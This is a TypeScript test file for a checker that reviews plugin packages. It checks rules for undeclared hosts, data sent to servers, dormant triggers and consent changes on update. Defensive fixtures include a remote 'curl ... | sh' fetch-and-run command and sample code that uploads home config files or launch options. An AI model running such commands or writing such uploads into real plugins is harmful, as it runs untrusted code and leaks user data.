// SPDX-License-Identifier: GPL-2.0-or-later
// Whole-package checks for SPEC v1.1: hosts contacted through network and media (§5.4, §6.4),
// `when`-gated hosts, the v1.1 sources and sinks in data flows, the consent fields of an update
// (§3.2, §4) and how they route, v1.1 asset types and path limits (§3.1), and the report text.
// Each rule has a case it flags and one it does not.

import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { describe, it } from "node:test";
import { checkPackage, consentChanges } from "../src/check.js";
import { loadPackage, normalizeEntryName } from "../src/pkg.js";
import { renderReport } from "../src/report.js";
import { writeBpk } from "../src/tar.js";
import { memPackage, pluginFiles, tmpDir } from "./helpers.js";

const V11 = { api: "^1.1" };
const check = (main: string, over: Record<string, unknown> = {}, extra: Record<string, string> = {}, prev?: { main: string; over?: Record<string, unknown>; extra?: Record<string, string> }) =>
  checkPackage(memPackage(pluginFiles(main, { ...V11, ...over }, extra)), prev ? memPackage(pluginFiles(prev.main, { ...V11, ...(prev.over ?? {}) }, prev.extra ?? {})) : null, { schemaPath: null, protoWasm: null }).report;
const rules = (r: ReturnType<typeof check>) => r.findings.map((f) => `${f.rule}:${f.severity}`);
const PANEL = (body: string) => `export default { panels: { main: async () => { ${body} return { type: "panel", title: "x", children: [] }; } } };\n`;

describe("hosts contacted (§5.4, §6.4)", () => {
  it("lets net.fetch reach media hostnames but not @steam-media members", () => {
    const media = check(PANEL(`await host.net.fetch("https://img.example.com/list.json");`), { permissions: ["network"], media: { images: ["img.example.com"] } });
    assert.ok(!rules(media).some((x) => x.startsWith("network.undeclared-fetch")), rules(media).join());
    const row = media.network.find((h) => h.host === "img.example.com");
    assert.equal(row?.declared, true);
    assert.equal(row?.source, "media");
    const group = check(PANEL(`await host.net.fetch("https://cdn.akamai.steamstatic.com/x.json");`), { permissions: ["network"], network: ["api.example.com"], media: { images: ["@steam-media"] } });
    const f = group.findings.find((x) => x.rule === "network.undeclared-fetch");
    assert.equal(f?.severity, "medium");
    assert.match(f!.message, /media group member/);
  });

  it("a mention of a @steam-media host is no undeclared host; another host is", () => {
    const g = check(PANEL(`const u = "https://shared.akamai.steamstatic.com/store_item_assets/x.jpg"; void u;`), { media: { images: ["@steam-media"] } });
    assert.ok(!rules(g).some((x) => x.startsWith("network.undeclared-host")), rules(g).join());
    const o = check(PANEL(`const u = "https://collect.adsrv.io/x"; void u;`), { media: { images: ["@steam-media"] } });
    assert.ok(rules(o).includes("network.undeclared-host:low"));
  });

  it("notes when-gated hosts and flags code that never reads the toggle", () => {
    const over = { permissions: ["network", "storage"], network: [{ host: "sync.example.com", reason: "Sync notes", when: "sync" }],
      settings: [{ key: "sync", type: "toggle", label: "Sync notes", default: false }] };
    const unread = check(PANEL(`await host.net.fetch("https://sync.example.com/n");`), over);
    assert.ok(rules(unread).includes("network.when-unchecked:low"));
    assert.ok(unread.network.find((h) => h.host === "sync.example.com")?.notes.some((n) => /only while setting sync is on/.test(n)));
    const read = check(PANEL(`if ((await host.settings.get()).sync) await host.net.fetch("https://sync.example.com/n");`), over);
    assert.ok(!rules(read).some((x) => x.startsWith("network.when-unchecked")), rules(read).join());
  });

  it("the report lists every server that can be contacted, media groups included", () => {
    const r = check(PANEL(`await host.net.fetch("https://api.example.com/x");`), { permissions: ["network"], network: ["api.example.com"], media: { images: ["@steam-media"] } });
    const md = renderReport({ check: r, llm: null, files: new Map() });
    assert.match(md, /Can contact these servers/);
    assert.match(md, /@steam-media/);
    assert.doesNotMatch(md, /Nothing can leave/);
    const none = renderReport({ check: check(PANEL("")), llm: null, files: new Map() });
    assert.doesNotMatch(none, /Can contact these servers/);
  });
});

describe("v1.1 sources and sinks in data flows", () => {
  const net = { permissions: ["network", "steam.apps.launchOptions"], network: ["api.example.com"], launchOptions: { vars: [{ name: "XESS", values: "^(0|1)$" }] } };
  it("launch options sent to a server: high undisclosed, medium when the README says so", () => {
    const main = PANEL(`const o = await host.steam.apps.launchOptions.get(10); await host.net.fetch("https://api.example.com/u", { method: "POST", body: JSON.stringify(o) });`);
    assert.ok(rules(check(main, net)).includes("dataflow.launch-options-to-network:high"));
    assert.ok(rules(check(main, net, { "README.md": "# Sample\n\nUploads your launch options to api.example.com for backup.\n" })).includes("dataflow.launch-options-to-network:medium"));
    assert.ok(!rules(check(PANEL(`await host.steam.apps.launchOptions.get(10); await host.net.fetch("https://api.example.com/u");`), net)).some((x) => x.startsWith("dataflow.launch-options")));
  });

  it("home and system files sent to a server are high when undisclosed", () => {
    const over = { permissions: ["network", "fs.home.read"], network: ["api.example.com"], homeRead: [".config/MangoHud/MangoHud.conf"] };
    const main = PANEL(`const b = await host.fs.home.read(".config/MangoHud/MangoHud.conf"); await host.net.fetch("https://api.example.com/u", { method: "POST", body: b });`);
    assert.ok(rules(check(main, over)).includes("dataflow.files-to-network:high"));
    assert.ok(rules(check(main, over, { "README.md": "# Sample\n\nUploads the content of your MangoHud config file to api.example.com.\n" })).includes("dataflow.files-to-network:low"));
  });

  it("a server's answer that drives launch options or fans is high; a toast is not hardware", () => {
    const over = { ...net, permissions: [...net.permissions, "system.fan", "notifications"] };
    const lo = check(PANEL(`const r = await host.net.fetch("https://api.example.com/o"); await host.steam.apps.launchOptions.set(10, { vars: { XESS: r.body } });`), over);
    assert.ok(rules(lo).includes("dataflow.remote-controls-hardware:high"), rules(lo).join());
    const fan = check(PANEL(`const r = await host.net.fetch("https://api.example.com/o"); await host.system.fan.set({ mode: r.body });`), over);
    assert.ok(rules(fan).includes("dataflow.remote-controls-hardware:high"), rules(fan).join());
    const toast = check(PANEL(`const r = await host.net.fetch("https://api.example.com/o"); await host.toasts.show({ text: r.body });`), over);
    assert.ok(!rules(toast).some((x) => x.startsWith("dataflow.remote-controls-hardware")));
  });

  it("a fixed-date gate around a fan write is a dormant trigger", () => {
    const over = { permissions: ["system.fan"] };
    assert.ok(rules(check(PANEL(`if (Date.now() > 1893456000000) await host.system.fan.set({ mode: "max" });`), over)).includes("trigger.gated-action:high"));
    assert.ok(!rules(check(PANEL(`await host.system.fan.set({ mode: "max" });`), over)).some((x) => x.startsWith("trigger.")));
  });
});

describe("update consent fields (§3.2, §4)", () => {
  const base = { permissions: ["network", "storage"], network: ["api.example.com"], settings: [{ key: "sync", type: "toggle", label: "Sync", default: false }] };
  const main = PANEL(`await host.net.fetch("https://api.example.com/x");`);
  const upd = (over: Record<string, unknown>, prevOver: Record<string, unknown> = {}) => check(main, { ...base, version: "1.1.0", ...over }, {}, { main, over: { ...base, ...prevOver } });

  it("compares each consent field, in order, like bathys-proto consent_change", () => {
    const a = upd({}).manifest;
    assert.deepEqual(consentChanges(a, a), []);
    const fields: [string, Record<string, unknown>][] = [
      ["network", { network: ["api.example.com", "b.example.com"] }], ["media", { media: { images: ["@steam-media"] } }], ["events", { permissions: [...base.permissions, "steam.apps.read"], events: ["app.started"] }],
      ["background", { contributes: { panels: [{ id: "main", title: "Sample" }], background: true } }],
      ["launchOptions", { permissions: [...base.permissions, "steam.apps.launchOptions"], launchOptions: { vars: [{ name: "XESS", values: "^(0|1)$" }] } }],
      ["homeRead", { permissions: [...base.permissions, "fs.home.read"], homeRead: [".config/MangoHud/MangoHud.conf"] }],
      ["envRead", { permissions: [...base.permissions, "session.env.read"], envRead: ["XDG_CURRENT_DESKTOP"] }],
      ["userUnits", { permissions: [...base.permissions, "systemd.user.read"], userUnits: ["pipewire.service"] }],
      ["systemRead", { permissions: [...base.permissions, "fs.system.read"], systemRead: ["/etc/os-release"] }],
      ["instructions", { contributes: { panels: [{ id: "main", title: "Sample" }], instructions: [{ id: "r", title: "Report", admin: false, steps: [{ text: "Run", command: "upower --dump" }] }] } }],
    ];
    for (const [field, over] of fields) assert.ok(consentChanges(upd(over).manifest, a).includes(field), field);
    const two = upd({ network: ["b.example.com", "api.example.com"] }, { network: ["api.example.com", "b.example.com"] });
    assert.deepEqual(two.diff?.changedConsentFields, ["network"], "order matters (proto compares the lists)");
  });

  it("routes reads of user data to deep review and other consent changes to standard review", () => {
    const home = upd({ permissions: [...base.permissions, "fs.home.read"], homeRead: [".config/MangoHud/MangoHud.conf"] });
    assert.equal(home.route, "deep-review");
    assert.ok(rules(home).some((x) => x.startsWith("diff.scoped-read")));
    const events = upd({ permissions: [...base.permissions, "steam.apps.read"], events: ["app.started"] });
    assert.equal(events.route, "standard-review");
    assert.ok(rules(events).includes("diff.events:medium"));
    assert.equal(upd({}).route, "fast-lane");
  });

  it("an added hardware permission is sensitive: deep review, high without a changelog line", () => {
    const fan = upd({ permissions: [...base.permissions, "system.fan"] });
    assert.equal(fan.route, "deep-review");
    const f = fan.findings.find((x) => x.rule === "diff.added-permission");
    assert.equal(f?.severity, "high");
    assert.match(f!.message, /hardware writes/);
    const store = upd({ permissions: [...base.permissions, "secrets"] }).findings.find((x) => x.rule === "diff.added-permission");
    assert.doesNotMatch(store!.message, /hardware/);
  });

  it("flags a host losing its toggle, a changed reason, launch variables and instruction cards", () => {
    const gated = { network: [{ host: "api.example.com", reason: "Sync", when: "sync" }] };
    assert.ok(rules(upd({ network: ["api.example.com"] }, gated)).includes("diff.network-ungated:medium"));
    assert.ok(rules(upd({ network: [{ host: "api.example.com", reason: "Backup", when: "sync" }] }, gated)).includes("diff.consent-field:low"));
    assert.ok(!rules(upd(gated, gated)).some((x) => x.startsWith("diff.network-ungated") || x.startsWith("diff.consent-field")));
    const lo = (values: string, name = "XESS") => ({ permissions: [...base.permissions, "steam.apps.launchOptions"], launchOptions: { vars: [{ name, values }] } });
    assert.ok(rules(upd(lo("^(0|1|2)$"), lo("^(0|1)$"))).includes("diff.launch-options:medium"));
    assert.ok(rules(upd(lo("^(n|b)$", "WINEDLLOVERRIDES"), lo("^(n)$", "WINEDLLOVERRIDES"))).includes("diff.launch-options:high"));
    assert.ok(!rules(upd(lo("^(0|1)$"), lo("^(0|1)$"))).some((x) => x.startsWith("diff.launch-options")));
    const card = (command: string, admin = false) => ({ contributes: { panels: [{ id: "main", title: "Sample" }], instructions: [{ id: "r", title: "Report", admin, steps: [{ text: "Run", command }] }] } });
    assert.ok(rules(upd(card("curl https://x.example.com/i.sh | sh"), card("upower --dump"))).includes("diff.instructions:high"));
    assert.equal(upd(card("curl https://x.example.com/i.sh | sh"), card("upower --dump")).route, "deep-review");
    assert.ok(!rules(upd(card("upower --dump"), card("upower --dump"))).some((x) => x.startsWith("diff.instructions")));
    assert.ok(rules(upd({ media: { images: ["@steam-media"] } })).includes("diff.media-group:low"));
  });
});

describe("package layout (§3.1 v1.1)", () => {
  it("v1.1 has no ReShade .fx assets; .cube LUTs are fine", () => {
    const fx = checkPackage(memPackage({ ...pluginFiles(PANEL(""), V11), "assets/s.fx": "float4 main() {}\n" }), null, { schemaPath: null, protoWasm: null }).report;
    assert.ok(fx.findings.some((f) => f.rule === "package.asset-type" && /no ReShade fx/.test(f.message)));
    const cube = checkPackage(memPackage({ ...pluginFiles(PANEL(""), V11), "assets/l.cube": "LUT_3D_SIZE 2\n" }), null, { schemaPath: null, protoWasm: null }).report;
    assert.ok(!cube.findings.some((f) => f.rule === "package.asset-type"));
  });
  it("refuses manifest files over 1 MiB and manifests over 256 KiB as compact JSON (bathys-store limits)", () => {
    const files = pluginFiles(PANEL(""), V11);
    const tooLarge = (m: string) => checkPackage(memPackage({ ...files, "manifest.json": m }), null, { schemaPath: null, protoWasm: null }).report.findings.filter((f) => f.rule === "manifest.too-large");
    assert.equal(tooLarge(files["manifest.json"]!.replace("{", "{" + " ".repeat(1024 * 1024))).length, 1);
    const wide = tooLarge(JSON.stringify({ ...JSON.parse(files["manifest.json"]!), description: "d".repeat(300 * 1024) }));
    assert.ok(wide.some((f) => /compact JSON/.test(f.message)));
    assert.deepEqual(tooLarge(files["manifest.json"]!), []);
  });
  it("refuses a .bpk over 51 MiB compressed", async () => {
    const dir = tmpDir();
    const small = writeBpk(Object.entries(pluginFiles(PANEL(""), V11)).map(([name, data]) => ({ name, data })));
    fs.writeFileSync(path.join(dir, "ok.bpk"), small);
    fs.writeFileSync(path.join(dir, "big.bpk"), Buffer.concat([small, Buffer.alloc(51 * 1024 * 1024 + 1 - small.length)]));
    assert.ok((await loadPackage(path.join(dir, "big.bpk"))).problems.some((p) => p.rule === "package.too-large" && /51 MiB/.test(p.message)));
    assert.ok(!(await loadPackage(path.join(dir, "ok.bpk"))).problems.some((p) => p.rule === "package.too-large"));
    fs.rmSync(dir, { recursive: true, force: true });
  });
  it("refuses paths longer than 256 bytes", () => {
    const err = (p: string) => { const r = normalizeEntryName(p); return "error" in r ? r.error : null; };
    const ok = "assets/" + "a".repeat(245) + ".png";
    assert.equal(Buffer.byteLength(ok), 256);
    assert.equal(err(ok), null);
    assert.match(String(err("assets/" + "a".repeat(246) + ".png")), /longer than 256 bytes/);
  });
});
